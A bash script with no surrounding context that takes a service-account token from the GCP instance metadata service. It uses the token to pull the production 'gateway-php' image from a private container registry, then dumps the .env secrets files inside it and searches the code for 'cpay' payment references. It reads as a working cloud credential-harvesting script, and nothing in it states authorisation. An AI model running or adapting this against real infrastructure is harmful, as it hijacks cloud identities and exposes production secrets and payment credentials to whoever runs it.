#!/bin/bash
TOK=$(curl -s -m 8 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
ACCEPT="application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json"
REPO=gateway-php
curl -s -m 20 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/tags/list" > /tmp/t.json
D=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/t.json")); m=j["manifest"]||{}; ks=m.keys.select{|k| (m[k]["tag"]||[]).include?("prod")}; puts (ks.max_by{|x| m[x]["timeUploadedMs"].to_i})')
curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$D" > /tmp/m1.json
M=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m1.json")); puts ((j["manifests"]||[]).find{|m| m.dig("platform","architecture")=="amd64"}||{})["digest"].to_s')
curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$M" > /tmp/m2.json
ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m2.json")); (j["layers"]||[]).each{|l| puts "#{l["size"]} #{l["digest"]}"}' > /tmp/layers.txt
echo "layers:"; cat /tmp/layers.txt | awk '{print $1}' | tr '\n' ' '; echo
mkdir -p /tmp/gw && cd /tmp/gw
while read -r sz dg; do
  if [ "$sz" -gt 95000000 ]; then echo "skip big $sz $dg"; continue; fi
  echo "layer $sz $dg"
  curl -sL -m 90 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/blobs/$dg" -o /tmp/L.tgz
  ENVS=$(tar -tzf /tmp/L.tgz 2>/dev/null | grep -E '(^|/)\.env($|\.)' | head -5)
  if [ -n "$ENVS" ]; then
    for p in $ENVS; do echo "--- $p"; tar -xzOf /tmp/L.tgz "$p" 2>/dev/null | head -60; done
  fi
  tar -xzf /tmp/L.tgz -C /tmp/gw --wildcards '*.php' '*.env' '*.yml' '*.yaml' 2>/dev/null
  rm -f /tmp/L.tgz
done < /tmp/layers.txt
echo "== grep cpay in gateway =="
timeout 60 grep -rIl -i 'cpay' /tmp/gw 2>/dev/null | head -20
timeout 60 grep -rIn -i 'cpay' /tmp/gw 2>/dev/null | head -20 | cut -c1-250
echo "== gateway .env files found =="
find /tmp/gw -name '.env*' -o -name '*.env' 2>/dev/null | head
